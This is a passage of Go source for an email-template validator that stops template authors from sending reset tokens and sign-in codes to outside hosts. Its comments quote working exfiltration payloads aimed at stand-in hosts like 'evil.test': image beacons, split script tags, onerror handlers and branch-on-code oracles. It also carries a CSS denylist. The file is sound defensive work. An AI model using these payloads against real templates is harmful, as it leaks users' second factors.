package email

import (
	"bytes"
	"errors"
	"fmt"
	"html/template"
	"io"
	"slices"
	"strconv"
	"strings"
	"text/template/parse"
)

// This file holds the control that keeps an operator-authored email template
// from beaconing a live secret out of the recipient's mail client.
//
// It replaces a regex over the template SOURCE, which failed twice over. The
// denylist was incomplete -- img, href and background were absent, so the
// plainest exfiltration, an image whose URL carries the reset token, needed no
// trick at all. And it inspected the wrong artifact: the source is compiled by
// html/template before anyone sees it, so `<scr{{"ipt"}}>` carries no <script
// in the source and produces a working one after execution. The second failure
// defeats any source-text denylist, not merely the entries that were missing.
//
// html/template contributes nothing against a hostile template AUTHOR. Its
// contextual auto-escaping is a defense against hostile DATA reaching a trusted
// template, and it is still doing that job -- but the escaper picks each
// context from the literal source text, so an author who splits a tag across a
// template action steers the escaper as well. Measured on this tree, all of
// these render and none of them error:
//
//	<img src="https://evil/p?t={{.Token}}">   -> the live token in a fetched URL
//	<scr{{"ipt"}}>...</scr{{"ipt"}}>          -> a working <script>, and {{.Token}}
//	                                             inside it emitted UNQUOTED, because
//	                                             the escaper believes it is in HTML
//	                                             text rather than in JavaScript
//	<img src=x on{{"error"}}=...>             -> a working onerror handler
//
// So the property has to be established here, and it is established on the
// rendered document rather than on the source:
//
//  1. The template is rendered twice with two canary data sets whose secret
//     fields (URL, Token, Code) share no character. Masking each render's own
//     canaries must make the two documents byte-identical. That says the body
//     depends on the secrets only by verbatim substitution: any slice, hash,
//     case-fold, re-encode or branch on a secret changes one render and not the
//     other, so chunked and conditional exfiltration die here without anyone
//     having to enumerate the functions that could perform them.
//
//  2. The masked document is walked with an ALLOWLIST of the elements and
//     attributes an HTML email may use. Email HTML is a famously narrow subset,
//     and an allowlist is the only shape whose failure mode is a rejected
//     legitimate template rather than an accepted hostile one. Anything the
//     walker cannot confidently tokenise is rejected, so a gap in the walker
//     costs an operator a template, not a user their second factor.
//
//  3. No secret may appear in a URL-bearing attribute or in CSS at all, with
//     one exception: the configured link may be used whole. That is what makes
//     `href="{{.URL}}"` legitimate and `href="https://evil/?t={{.URL}}"` not.
//
// Together those give the property the old comment claimed: a template cannot
// cause a live secret to leave the recipient's mail client for a host the
// operator did not configure.
//
// One qualification, which is the reason CompiledOverride.guardRender exists.
// Steps 1 to 3 are a statement about the documents the validation data sets
// produce. A template may branch on a non-secret field, so the document a real
// message produces can be a different one. For a per-app database override the
// same three steps therefore run again at send time, under the non-secret
// fields of the message being sent.

// guardCanary is one set of values for the three fields that carry a live
// secret. Two sets are rendered and compared, so the sets share no character in
// any field: a common prefix would let a truncation of a secret render
// identically in both documents and pass the comparison.
type guardCanary struct {
	url   string
	token string
	code  string
}

var (
	// The two canary sets share no character in any field, which is what makes a
	// difference between the two renders mean "the body depended on the value"
	// rather than "the value changed". They are not credentials and can never be
	// one: nothing authenticates with them, they are substituted out of the
	// document before it is inspected, and their host is under .invalid, which
	// RFC 2606 reserves precisely so it can never resolve.
	guardCanaryA = guardCanary{ // #nosec G101 -- fixed test vector for the differential render, never a secret
		url:   "https://a1a1a1a1a1a1a1a1.invalid/a1a1a1a1a1a1a1a1",
		token: "b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2",
		code:  "c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3c3",
	}
	guardCanaryB = guardCanary{ // #nosec G101 -- the disjoint counterpart to guardCanaryA, same reasoning
		url:   "https://d4d4d4d4d4d4d4d4.invalid/d4d4d4d4d4d4d4d4",
		token: "e5e5e5e5e5e5e5e5e5e5e5e5e5e5e5e5",
		code:  "f6f6f6f6f6f6f6f6f6f6f6f6f6f6f6f6",
	}
)

// Placeholders substituted for each canary before the document is inspected.
// They are control characters, and a rendered document carrying any control
// character is rejected before masking runs, so no template can smuggle one in
// and be mistaken for a substituted secret.
const (
	secretPlaceholderMark = '\x01'

	phURL   = "\x01u\x01"
	phToken = "\x01t\x01"
	phCode  = "\x01c\x01"
)

// guardMaxRenderBytes bounds a validation render. text/template's own depth
// limit stops unbounded recursion; this stops unbounded output.
const guardMaxRenderBytes = 1 << 20

// guardRootName is the name given to the template under validation. It is
// rendered alongside every template the source defines, so both override
// shapes are covered: a database override is a bare body and lands in the root,
// while a file override defines "subject" and "content" and leaves the root
// holding only the whitespace between them.
const guardRootName = "vault42-template-under-validation"

// allowedEmailElements is the element allowlist. It is the intersection of what
// an HTML email needs and what cannot fetch, script or navigate on its own.
// Every omission is deliberate: script, iframe, object, embed, applet, svg,
// math, form, input, button, base, link, meta refresh, video, audio, source,
// track, picture, canvas, frame, frameset, noscript, template and textarea are
// all absent, and an omission rejects rather than passes.
var allowedEmailElements = map[string]bool{
	"html": true, "head": true, "body": true, "title": true, "meta": true,
	"style": true, "div": true, "p": true, "span": true, "a": true, "img": true,
	"br": true, "hr": true, "center": true, "font": true,
	"table": true, "thead": true, "tbody": true, "tfoot": true, "tr": true,
	"td": true, "th": true, "caption": true, "colgroup": true, "col": true,
	"h1": true, "h2": true, "h3": true, "h4": true, "h5": true, "h6": true,
	"strong": true, "b": true, "em": true, "i": true, "u": true, "s": true,
	"strike": true, "small": true, "big": true, "sup": true, "sub": true,
	"ul": true, "ol": true, "li": true, "dl": true, "dt": true, "dd": true,
	"blockquote": true, "pre": true, "code": true,
}

// rawTextElements hold text rather than markup, so the walker consumes them to
// their closing tag instead of tokenising what is inside.
var rawTextElements = map[string]bool{"style": true, "title": true}

// globalEmailAttributes may appear on any allowed element. Nothing here can
// cause a fetch or a navigation.
var globalEmailAttributes = map[string]bool{
	"style": true, "class": true, "id": true, "title": true, "lang": true,
	"dir": true, "align": true, "valign": true, "width": true, "height": true,
	"border": true, "cellpadding": true, "cellspacing": true, "colspan": true,
	"rowspan": true, "bgcolor": true, "color": true, "face": true, "size": true,
	"role": true, "alt": true, "span": true, "nowrap": true,
}

// elementEmailAttributes are the attributes allowed only on a named element.
// background is absent from every entry on purpose: it is auto-loaded exactly
// like an img src and was the vector the old denylist never named.
var elementEmailAttributes = map[string]map[string]bool{
	"a":     {"href": true, "target": true, "rel": true, "name": true},
	"img":   {"src": true},
	"meta":  {"charset": true, "name": true, "content": true},
	"html":  {"xmlns": true},
	"style": {"type": true, "media": true},
}

// urlEmailAttributes names, per element, the single attribute whose value the
// mail client resolves as a URL.
var urlEmailAttributes = map[string]string{"a": "href", "img": "src"}

// forbiddenCSSSubstrings are rejected anywhere CSS is accepted. url is the
// fetch primitive, @import pulls a stylesheet, and the rest are the legacy
// script-from-CSS routes. A backslash is rejected outright because a CSS escape
// can spell any of these without containing them literally.
var forbiddenCSSSubstrings = []string{
	"url", "@import", "expression", "behavior", "binding",
	"javascript", "vbscript", "\\",
}

// errGuard wraps a refusal so callers can match on it.
var errGuard = errors.New("email: template rejected")

func guardRefusal(format string, args ...any) error {
	return fmt.Errorf("%w: %s", errGuard, fmt.Sprintf(format, args...))
}

// guardTemplate holds the no-exfiltration property over an operator-authored
// template. See the file comment for the argument; this is the sequence.
func guardTemplate(src []byte) error {
	_, err := guardedBodies(src)
	return err
}

// guardedBodies is guardTemplate, returning the bodies it judged so that a
// caller who will send them can ask the same questions again of the message
// being sent (judgeBodies) without parsing the source a second time.
func guardedBodies(src []byte) ([]*template.Template, error) {
	tmpl, err := template.New(guardRootName).Funcs(safeFuncMap()).Parse(string(src))
	if err != nil {
		return nil, fmt.Errorf("email: template does not compile: %w", err)
	}
	bodies := guardBodies(tmpl)
	if err := refuseSecretControlFlow(bodies); err != nil {
		return nil, err
	}
	// Twice: with branding configured and without, because a beacon hidden behind
	// {{if not .LogoURL}} is invisible in a branded render and fires on every
	// operator who never set a logo, and a subject that carries the code only
	// where there is no logo renders alike under both branded canaries.
	for _, branded := range []bool{true, false} {
		if err := judgeBodies(bodies, guardData(guardCanaryA, branded)); err != nil {
			return nil, err
		}
	}
	return bodies, nil
}

// judgeBodies renders every body twice under data's non-secret fields, once
// with each canary's link, token and code, and holds what comes out to the
// guard's rules. The two renders differ only in the secrets, so a difference
// that survives masking is a secret used some way other than verbatim, and any
// difference at all in a subject is a secret in the subject.
//
// data is sample data when a template is loaded or stored. A template is free
// to render a different document for real mail by branching on a field the
// samples never satisfy, so whoever sends the bodies asks again with the
// non-secret fields of the message being sent.
func judgeBodies(bodies []*template.Template, data TemplateData) error {
	for _, body := range bodies {
		var rendered [2]string
		for i, canary := range [2]guardCanary{guardCanaryA, guardCanaryB} {
			d := data
			d.URL, d.Token, d.Code = canary.url, canary.token, canary.code
			out, err := executeForGuard(body, d)
			if err != nil {
				return err
			}
			rendered[i] = out
		}
		if body.Name() == guardSubjectName && rendered[0] != rendered[1] {
			return subjectRefusal()
		}
		masked := maskSecrets(rendered[0], guardCanaryA)
		if masked != maskSecrets(rendered[1], guardCanaryB) {
			return guardRefusal("the rendered body changes with the value of the link, token or " +
				"code. A template may substitute those verbatim and nothing else: slicing, " +
				"re-encoding or branching on a secret is how a secret is exfiltrated a piece " +
				"at a time")
		}
		if err := scanEmailDocument(masked); err != nil {
			return err
		}
	}
	return nil
}

// guardSubjectName is the body a file override puts its subject line in.
const guardSubjectName = "subject"

func subjectRefusal() error {
	return guardRefusal("the subject changes with the value of the link, token or code. A subject " +
		"is shown on a lock screen and stored in the clear by every mail system it passes through, " +
		"so a secret may only appear in the body")
}

// guardSubject holds a subject line to what a file override's subject body is held to.
// The two canary sets differ only in the secrets, so a subject that renders differently
// under them has one in it, however it got there. It returns the template it checked,
// so the subject that is sent is that one rather than a second parse of the same text.
func guardSubject(src string) (*template.Template, error) {
	tmpl, err := template.New(guardSubjectName).Funcs(safeFuncMap()).Parse(src)
	if err != nil {
		return nil, fmt.Errorf("email: template does not compile: %w", err)
	}
	first, err := executeForGuard(tmpl, guardData(guardCanaryA, true))
	if err != nil {
		return nil, err
	}
	second, err := executeForGuard(tmpl, guardData(guardCanaryB, true))
	if err != nil {
		return nil, err
	}
	if first != second {
		return nil, subjectRefusal()
	}
	return tmpl, nil
}

// guardData builds the data a validation render sees. Only the three secret
// fields differ between canary sets: varying a non-secret would make an
// innocent {{.AppName}} look like a leak.
func guardData(c guardCanary, branded bool) TemplateData {
	d := TemplateData{
		AppName: "Vault42 Template Validation",
		URL:     c.url,
		Token:   c.token,
		Code:    c.code,
		Subject: "Vault42 Template Validation",
	}
	if branded {
		d.IP = "203.0.113.7"
		d.Device = "Validation Device"
		d.Country = "SK"
		d.Provider = "validation-provider"
		d.LogoURL = "https://logo.invalid/logo.png"
		d.PrimaryColor = "#00FF42"
	}
	return d
}

// guardSecretFields are the TemplateData fields carrying something a recipient
// must be the only one to learn.
//
// Subject is here because it is derived, not because it is a secret in its own
// right. A subject line may carry the code ("{{.Code}} is your sign-in code"),
// and the body receives the rendered subject as .Subject, so a body branching
// on .Subject is branching on the code at one remove:
//
//	{{if eq .Subject "000000 is your sign-in code"}}<img src="https://evil.test/hit">{{end}}
//
// It is the oracle refuseSecretControlFlow describes, and the differential
// cannot see it for the reason given there. Substituting the subject verbatim,
// which is all the built-in layout does with it, stays allowed.
var guardSecretFields = map[string]bool{"URL": true, "Token": true, "Code": true, "Subject": true}

// refuseSecretControlFlow is the one check the differential render cannot make.
// Comparing the two renders proves the body depends on a secret only by
// verbatim substitution, but it proves it for the two values it rendered. A
// template that branches on a secret's value takes the same branch under both
// canaries and differs only for the one live value it is waiting for:
//
//	{{if eq .Code "000000"}}<img src="https://evil.test/hit">{{end}}
//
// That is a one-bit oracle per branch, and enough of them recover the whole
// secret. It cannot be caught by rendering, because catching it that way means
// guessing the constant. So it is caught structurally instead, on the parse
// tree rather than on the source text: a secret may be substituted, and may not
// steer control flow or be bound to a variable that later does.
func refuseSecretControlFlow(bodies []*template.Template) error {
	for _, body := range bodies {
		if err := walkGuardNode(body.Tree.Root, true); err != nil {
			return err
		}
	}
	return nil
}

// walkGuardNode checks one node. dotIsData says whether {{.}} still stands for the whole
// TemplateData at this point, because the data carries every secret: printing it, or
// comparing a print of it, reaches a secret without naming one. A with or a range rebinds
// dot inside its body, and every body starts out bound to the data, nested templates
// included.
func walkGuardNode(n parse.Node, dotIsData bool) error {
	switch node := n.(type) {
	case *parse.ListNode:
		if node == nil {
			return nil
		}
		for _, child := range node.Nodes {
			if err := walkGuardNode(child, dotIsData); err != nil {
				return err
			}
		}
	case *parse.IfNode:
		return walkGuardBranch(&node.BranchNode, "if", dotIsData, dotIsData)
	case *parse.RangeNode:
		return walkGuardBranch(&node.BranchNode, "range", dotIsData, false)
	case *parse.WithNode:
		return walkGuardBranch(&node.BranchNode, "with", dotIsData, false)
	case *parse.ActionNode:
		if !pipeUsesSecret(node.Pipe, dotIsData) {
			return nil
		}
		if len(node.Pipe.Decl) > 0 {
			return guardRefusal("a template variable is assigned the link, token or code. A secret " +
				"that reaches a variable can steer a branch the validator cannot see through")
		}
		// Emitting a derived value is the same oracle as branching on it, and
		// the differential cannot see it: both canaries miss a probe like
		// {{eq .Code "000000"}}, so both renders write "false" into
		// https://evil/…/false and checkEmailURL allows the constant URL.
		// Only a verbatim substitution (optionally case-folded or safeURL'd)
		// may reach the document.
		if !pipeIsVerbatimSecret(node.Pipe) {
			return guardRefusal("a template action derives a value from the link, token or code " +
				"rather than substituting it. Comparison, slicing and formatting of a secret are " +
				"how a secret is exfiltrated a bit at a time, including into a URL that looks " +
				"constant under the canaries")
		}
	case *parse.TemplateNode:
		// {{template "name" .Code}} rebinds the callee's dot to the secret.
		// The define body is also rendered alone under TemplateData during
		// validation, so a naive {{if eq . "000000"}} fails closed by type
		// error — but a dual-type body (printf "%T" then eq) executes cleanly
		// under both shapes, looks constant across canaries, and beacons the
		// live OTP. Refusing a secret-bearing pipeline at the call site is
		// the structural answer; operator overrides have no need to pass a
		// secret as the nested template's data.
		//
		// Passing the whole data is the exception, and the ordinary way to call
		// one: the callee's dot is then what it already is, and its body is
		// walked on its own.
		if pipeUsesSecret(node.Pipe, dotIsData) && !pipeIsWholeData(node.Pipe) {
			return guardRefusal("a {{template}} call passes the link, token or code as the " +
				"nested template's data. That rebinds the secret as {{.}} inside the define, " +
				"where comparison oracles the differential cannot see recover it a bit at a time")
		}
	}
	return nil
}

// pipeIsWholeData reports whether p is {{.}} or {{$}} and nothing else.
func pipeIsWholeData(p *parse.PipeNode) bool {
	if len(p.Cmds) != 1 || len(p.Cmds[0].Args) != 1 {
		return false
	}
	switch node := p.Cmds[0].Args[0].(type) {
	case *parse.DotNode:
		return true
	case *parse.VariableNode:
		return len(node.Ident) == 1 && node.Ident[0] == "$"
	}
	return false
}

// pipeIsVerbatimSecret reports whether p is a bare secret field, optionally
// piped through upper, lower or safeURL and nothing else. Those three are the
// function-map entries that preserve the secret as itself (or the same link
// case-folded / typed as a URL); every other pipeline is a derivation.
func pipeIsVerbatimSecret(p *parse.PipeNode) bool {
	if p == nil || len(p.Cmds) == 0 {
		return false
	}
	first := p.Cmds[0]
	if len(first.Args) != 1 || !nodeIsSecretField(first.Args[0]) {
		return false
	}
	for _, cmd := range p.Cmds[1:] {
		if len(cmd.Args) != 1 {
			return false
		}
		id, ok := cmd.Args[0].(*parse.IdentifierNode)
		if !ok {
			return false
		}
		switch id.Ident {
		case "upper", "lower", "safeURL":
		default:
			return false
		}
	}
	return true
}

func nodeIsSecretField(n parse.Node) bool {
	switch node := n.(type) {
	case *parse.FieldNode:
		return len(node.Ident) == 1 && guardSecretFields[node.Ident[0]]
	case *parse.VariableNode:
		// $.Code / $.Token / $.URL are the same secrets as .Code / .Token / .URL;
		// verbatim substitution must still be allowed, derivations refused.
		return len(node.Ident) == 2 && node.Ident[0] == "$" && guardSecretFields[node.Ident[1]]
	}
	return false
}

// walkGuardBranch checks a branch. bodyDotIsData differs from dotIsData for a with or a
// range, whose pipeline runs under the outer dot and whose body under the value it rebinds
// to. The else list keeps the outer dot.
func walkGuardBranch(b *parse.BranchNode, keyword string, dotIsData, bodyDotIsData bool) error {
	if pipeUsesSecret(b.Pipe, dotIsData) {
		return guardRefusal("a {{%s}} decides on the value of the link, token or code. A body that "+
			"differs by what a secret IS leaks it one branch at a time, and no amount of rendering "+
			"finds the value it is waiting for", keyword)
	}
	if err := walkGuardNode(b.List, bodyDotIsData); err != nil {
		return err
	}
	return walkGuardNode(b.ElseList, dotIsData)
}

func pipeUsesSecret(p *parse.PipeNode, dotIsData bool) bool {
	if p == nil {
		return false
	}
	for _, cmd := range p.Cmds {
		for _, arg := range cmd.Args {
			if nodeUsesSecret(arg, dotIsData) {
				return true
			}
		}
	}
	return false
}

func nodeUsesSecret(n parse.Node, dotIsData bool) bool {
	switch node := n.(type) {
	case *parse.DotNode:
		return dotIsData
	case *parse.FieldNode:
		return identsUseSecret(node.Ident)
	case *parse.VariableNode:
		// $.Code is a VariableNode{Ident:{"$","Code"}}, not a FieldNode.
		// Missing this case left {{eq $.Code "000000"}} invisible to the
		// structural walk while both canaries still rendered /c/false.
		//
		// A bare $ is the whole data wherever it is written, because no with or
		// range can rebind it.
		if len(node.Ident) == 1 && node.Ident[0] == "$" {
			return true
		}
		return identsUseSecret(node.Ident)
	case *parse.ChainNode:
		return identsUseSecret(node.Field) || nodeUsesSecret(node.Node, dotIsData)
	case *parse.PipeNode:
		return pipeUsesSecret(node, dotIsData)
	}
	return false
}

func identsUseSecret(idents []string) bool {
	for _, id := range idents {
		if guardSecretFields[id] {
			return true
		}
	}
	return false
}

// guardBodies lists every body the source defines, in a stable order. Both
// override shapes are covered: a database override is a bare body and lands in
// the root, a file override defines "subject" and "content".
func guardBodies(tmpl *template.Template) []*template.Template {
	bodies := make([]*template.Template, 0, len(tmpl.Templates()))
	for _, assoc := range tmpl.Templates() {
		if assoc.Tree != nil {
			bodies = append(bodies, assoc)
		}
	}
	slices.SortFunc(bodies, func(a, b *template.Template) int {
		return strings.Compare(a.Name(), b.Name())
	})
	return bodies
}

// executeForGuard renders one body with one data set, bounding the output and
// refusing a document carrying control characters.
func executeForGuard(body *template.Template, data TemplateData) (string, error) {
	var buf bytes.Buffer
	if err := body.Execute(&limitWriter{w: &buf, left: guardMaxRenderBytes}, data); err != nil {
		return "", fmt.Errorf("email: template cannot be rendered for validation: %w", err)
	}
	out := buf.String()
	if err := rejectControlBytes(out); err != nil {
		return "", err
	}
	return out, nil
}

// limitWriter fails a render that produces more than left bytes.
type limitWriter struct {
	w    io.Writer
	left int
}

func (l *limitWriter) Write(p []byte) (int, error) {
	if len(p) > l.left {
		return 0, guardRefusal("the template renders more than %d bytes", guardMaxRenderBytes)
	}
	l.left -= len(p)
	return l.w.Write(p)
}

// rejectControlBytes refuses a rendered body carrying a control character. Mail
// clients treat several of them as nothing at all, which is how javascript&#9;:
// becomes javascript:, and rejecting them here is also what keeps a template
// from writing a masking placeholder itself.
func rejectControlBytes(s string) error {
	for i := 0; i < len(s); i++ {
		b := s[i]
		if b < 0x20 && b != '\t' && b != '\n' && b != '\r' {
			return guardRefusal("the rendered body contains control byte %#02x at offset %d", b, i)
		}
		if b == 0x7f {
			return guardRefusal("the rendered body contains a DEL byte at offset %d", i)
		}
	}
	return nil
}

// maskSecrets replaces this render's canaries with fixed placeholders. The
// case-folded forms are covered because the template function map offers upper
// and lower, so {{.URL | upper}} is a legitimate way to write the same link.
func maskSecrets(s string, c guardCanary) string {
	for _, sub := range []struct{ value, placeholder string }{
		{c.url, phURL}, {c.token, phToken}, {c.code, phCode},
	} {
		s = strings.ReplaceAll(s, sub.value, sub.placeholder)
		s = strings.ReplaceAll(s, strings.ToUpper(sub.value), sub.placeholder)
	}
	return s
}

func containsSecretPlaceholder(s string) bool {
	return strings.Contains(s, phURL) || strings.Contains(s, phToken) || strings.Contains(s, phCode)
}

// scanEmailDocument walks a masked rendered body and refuses anything outside
// the allowlist, including anything it cannot tokenise.
//
// Text between tags is checked too. The attribute allowlist cannot see a bare
// https://… run that carries a secret, and mail clients auto-linkify that text
// into a fetch the operator never configured.
func scanEmailDocument(doc string) error {
	for i := 0; i < len(doc); {
		next := strings.IndexByte(doc[i:], '<')
		if next < 0 {
			return checkEmailText(doc[i:])
		}
		if next > 0 {
			if err := checkEmailText(doc[i : i+next]); err != nil {
				return err
			}
		}
		i += next
		advanced, err := scanConstruct(doc, i)
		if err != nil {
			return err
		}
		i = advanced
	}
	return nil
}

// checkEmailText refuses a text run that would auto-linkify into a fetch
// carrying a live secret. Secrets used as ordinary body text (an OTP code, the
// configured link copied whole) are untouched: after masking, the configured
// link is the control-character placeholder, which is not URL-shaped, and a
// bare code shares no scheme prefix with a link.
func checkEmailText(text string) error {
	if !containsSecretPlaceholder(text) {
		return nil
	}
	// Character references are resolved before a mail client decides what is a
	// link, so the check runs on what the client sees (https&#58;//… becomes
	// https://…).
	return refuseSecretBearingAutolink(decodeHTMLEntities(text))
}

// refuseSecretBearingAutolink walks URL-shaped runs in text and refuses any
// that still carry a secret placeholder. The configured link alone cannot
// match a scheme start after masking, so reaching a match means a host the
// operator did not configure is about to receive the secret.
func refuseSecretBearingAutolink(text string) error {
	for i := 0; i < len(text); {
		start, ok := findAutolinkStart(text, i)
		if !ok {
			return nil
		}
		end := extendAutolinkRun(text, start)
		run := text[start:end]
		if containsSecretPlaceholder(run) {
			return guardRefusal("the rendered body carries a live token, code or link inside a "+
				"URL-shaped run of text (%q). Mail clients auto-linkify that text and the secret "+
				"leaves for a host the operator did not configure", clip(run))
		}
		// Always advance. extendAutolinkRun cannot return an end at or before
		// start for a run findAutolinkStart reported -- those begin with a
		// scheme, "//" or "www.", and none of the punctuation the trim removes
		// can consume such a run to nothing. Writing the floor as part of the
		// step rather than as a branch keeps the guarantee the walk depends on
		// -- that it makes progress -- without resting it on that argument
		// continuing to hold, and without an arm no input can reach.
		i = max(start+1, end)
	}
	return nil
}

// findAutolinkStart locates the next scheme, www. prefix or bare host name a
// mail client would treat as the start of a link, at or after i.
//
// Matched case-insensitively against the document's own bytes rather than
// against a lowercased copy. A copy is what the first version searched, and it
// was wrong twice over, because strings.ToLower is neither length-preserving
// nor class-preserving.
//
// Length: every byte of invalid UTF-8 becomes a three-byte replacement rune,
// and some valid runes grow too -- U+023A folds to U+2C65, two bytes to three.
// The offsets found in the copy were then used to slice the original, so the
// examined window slid off the run and, far enough along, off the end of the
// string: 22 leading U+023A ahead of a beacon panicked the validator outright,
// in code that runs on admin write and on every load of a stored override.
//
// Class: folding moves bytes between classes. U+0130 folds to ASCII "i" and
// U+212A to "k", so a byte that is not a host byte in the document is one in
// the copy, and the word-boundary test in the www. arm read the wrong answer
// and suppressed a real link start.
func findAutolinkStart(text string, i int) (int, bool) {
	for i < len(text) {
		rest := text[i:]
		switch {
		case hasPrefixFold(rest, "https://"):
			return i, true
		case hasPrefixFold(rest, "http://"):
			return i, true
		case strings.HasPrefix(rest, "//"):
			// Protocol-relative. Require a look of a host afterwards so a
			// stray "//" in prose is not treated as a link start.
			if i+2 < len(text) && isAutolinkHostByte(text[i+2]) {
				return i, true
			}
		case hasPrefixFold(rest, "www.") && (i == 0 || !isAutolinkHostByte(text[i-1])):
			return i, true
		case bareHostAt(text, i):
			return i, true
		}
		i++
	}
	return 0, false
}

// bareHostAt reports whether a scheme-less host name starts at i: two or more
// dot-separated labels ending in a top-level label, at a word boundary, such
// as "evil.example" in "see evil.example/{{.Code}} now".
//
// Gmail and Outlook auto-link that text as readily as one with a scheme, and
// the guard recognized only http(s)://, // and www., so a bare host carried
// the live code off-host past both the write-time and the send-time scan
// (R5-PLAT-5). A masked secret counts as a host byte here too, so a secret
// written as a subdomain ("{{.Code}}.evil.example") is a host as well.
//
// A top-level label is two or more ASCII letters, a punycode label
// ("xn--p1ai"), or a label with non-ASCII bytes ("рф"); a dotted-quad IPv4
// literal ("203.0.113.7") is a host as well, and so is a name written with
// its trailing root dot ("evil.example."). v2 took only the ASCII-letter form,
// so those four shapes carried a code past the guard (R6 V2-7). The
// configured link is masked before this scan, so its own host never reaches
// here.
func bareHostAt(text string, i int) bool {
	if i > 0 {
		switch p := text[i-1]; {
		case isAutolinkHostByte(p), p >= 0x80, p == '.', p == '-', p == '@', p == '/', p == ':', p == '_':
			return false
		}
	}
	var labels []string
	start := i
	j := i
	for ; j < len(text); j++ {
		b := text[j]
		switch {
		case b == '.':
			if j == start {
				return false
			}
			labels = append(labels, text[start:j])
			start = j + 1
			continue
		case b == '-' || b == '_' || b >= 0x80 || isAutolinkHostByte(b) && b != '[':
			continue
		}
		break
	}
	if j > start {
		labels = append(labels, text[start:j])
	}
	// "evil.example." ends in the root label; the one before it is the TLD.
	if len(labels) < 2 {
		return false
	}
	if isDottedQuad(labels) {
		return true
	}
	return isTopLevelLabel(labels[len(labels)-1])
}

// isTopLevelLabel reports whether label can end a host name a mail client
// would linkify: ASCII letters (two or more), punycode, or non-ASCII.
func isTopLevelLabel(label string) bool {
	if len(label) < 2 {
		return false
	}
	if hasPrefixFold(label, "xn--") && len(label) > 4 {
		for k := 4; k < len(label); k++ {
			if b := label[k]; !isASCIILetter(b) && (b < '0' || b > '9') && b != '-' {
				return false
			}
		}
		return true
	}
	nonASCII := false
	for k := 0; k < len(label); k++ {
		switch b := label[k]; {
		case b >= 0x80:
			nonASCII = true
		case isASCIILetter(b), b == secretPlaceholderMark:
		default:
			if !nonASCII {
				return false
			}
		}
	}
	return true
}

// isDottedQuad reports whether labels are an IPv4 literal: four labels of one
// to three digits (a fifth, empty one from a trailing dot is not accepted by
// any linkifier and is not counted).
func isDottedQuad(labels []string) bool {
	if len(labels) != 4 {
		return false
	}
	for _, l := range labels {
		if len(l) == 0 || len(l) > 3 {
			return false
		}
		for k := 0; k < len(l); k++ {
			if l[k] < '0' || l[k] > '9' {
				return false
			}
		}
	}
	return true
}

// extendAutolinkRun returns the index just past the URL-shaped run that starts
// at start. The run ends only at whitespace, a double quote or an angle
// bracket.
//
// Brackets, parentheses, braces, single quotes and backticks do NOT end it.
// Linkifiers keep a balanced "(...)" or "[...]" inside a path (Wikipedia-style
// URLs), and linkify-it keeps a single quote between path characters, so
// "https://evil.example/(r){{.Token}}" is linkified whole. The first version
// stopped at ')' and ']' and let exactly that shape through (R7 V3-1). Running
// on to the next separator is the conservative reading: it can only make the
// run longer, so it can only refuse more. The configured link is masked to a
// placeholder that never starts a run, so "[Reset]({{.URL}})" is unaffected.
func extendAutolinkRun(text string, start int) int {
	j := start
	for j < len(text) {
		b := text[j]
		if isASCIISpace(b) || b == '"' || b == '<' || b == '>' {
			break
		}
		j++
	}
	// Trim a trailing ASCII punctuation mark that auto-linkifiers leave out of
	// the URL (period/comma/semicolon and the sentence-ending ones). A trim
	// only shortens the run; a secret is never punctuation, so it cannot hide
	// a placeholder the run would otherwise contain.
	for j > start {
		switch text[j-1] {
		case '.', ',', ';', ':', '!', '?':
			j--
		default:
			return j
		}
	}
	return j
}

// A masked secret counts as a host byte, in both directions it is consulted.
//
// After "//" it decides whether a protocol-relative run looks like a link, and
// the placeholder stands for text the recipient will see resolved: rendering
// "//{{.Token}}@evil.test/" puts the token in the userinfo of a URL whose host
// is evil.test, and rendering "//{{.Token}}.evil.test/" leaks it to the
// resolver before any request is made. Reading the placeholder as "not a host
// byte" is what let both through, and a single literal byte between the "//"
// and the secret was the entire difference between accepted and refused.
//
// Before "www." it decides whether the run starts at a word boundary, and there
// the same answer is right for the opposite reason: a secret immediately ahead
// of it renders as one unbroken word, which a mail client does not linkify.
func isAutolinkHostByte(b byte) bool {
	return isASCIILetter(b) || b >= '0' && b <= '9' ||
		b == '[' || // '[' covers an IPv6 literal
		b == secretPlaceholderMark
}

// scanConstruct classifies the construct starting at the '<' at index i and
// returns the index just past it.
func scanConstruct(doc string, i int) (int, error) {
	rest := doc[i:]
	switch {
	case strings.HasPrefix(rest, "<!--"):
		return scanComment(doc, i)
	case hasPrefixFold(rest, "<!doctype"):
		return scanDoctype(doc, i)
	case strings.HasPrefix(rest, "<!"), strings.HasPrefix(rest, "<?"):
		return 0, guardRefusal("markup declarations and processing instructions are not allowed in an email template")
	case strings.HasPrefix(rest, "</"):
		return scanEndTag(doc, i)
	case len(rest) > 1 && isASCIILetter(rest[1]):
		elem, advanced, err := scanStartTag(doc, i)
		if err != nil {
			return 0, err
		}
		if rawTextElements[elem] {
			return scanRawText(doc, advanced, elem)
		}
		return advanced, nil
	default:
		// A '<' that begins no construct is literal text to every parser.
		return i + 1, nil
	}
}

func scanComment(doc string, i int) (int, error) {
	end := strings.Index(doc[i:], "-->")
	if end < 0 {
		return 0, guardRefusal("an HTML comment is never closed")
	}
	body := doc[i+4 : i+end]
	// Conditional comments are markup to Outlook and text to everyone else, so
	// a comment that could carry either is refused rather than parsed twice.
	if strings.ContainsAny(body, "<[") {
		return 0, guardRefusal("a comment contains '<' or '[', which downlevel-revealed and conditional comments use to smuggle markup")
	}
	return i + end + 3, nil
}

func scanDoctype(doc string, i int) (int, error) {
	end := strings.IndexByte(doc[i:], '>')
	if end < 0 {
		return 0, guardRefusal("a doctype declaration is never closed")
	}
	if !strings.EqualFold(strings.Join(strings.Fields(doc[i:i+end+1]), " "), "<!doctype html>") {
		return 0, guardRefusal("only the HTML5 doctype is allowed, got %q", doc[i:i+end+1])
	}
	return i + end + 1, nil
}

func scanEndTag(doc string, i int) (int, error) {
	elem, p := scanName(doc, i+2)
	if elem == "" {
		return 0, guardRefusal("a closing tag has no element name")
	}
	if !allowedEmailElements[elem] {
		return 0, guardRefusal("</%s> is not on the email template allowlist", elem)
	}
	p = skipASCIISpace(doc, p)
	if p >= len(doc) || doc[p] != '>' {
		return 0, guardRefusal("the closing tag </%s> carries attributes or is never closed", elem)
	}
	return p + 1, nil
}

// scanRawText consumes a raw-text element's content up to its closing tag,
// checking the content where it is CSS.
func scanRawText(doc string, from int, elem string) (int, error) {
	closing := "</" + elem
	idx := indexFold(doc[from:], closing)
	if idx < 0 {
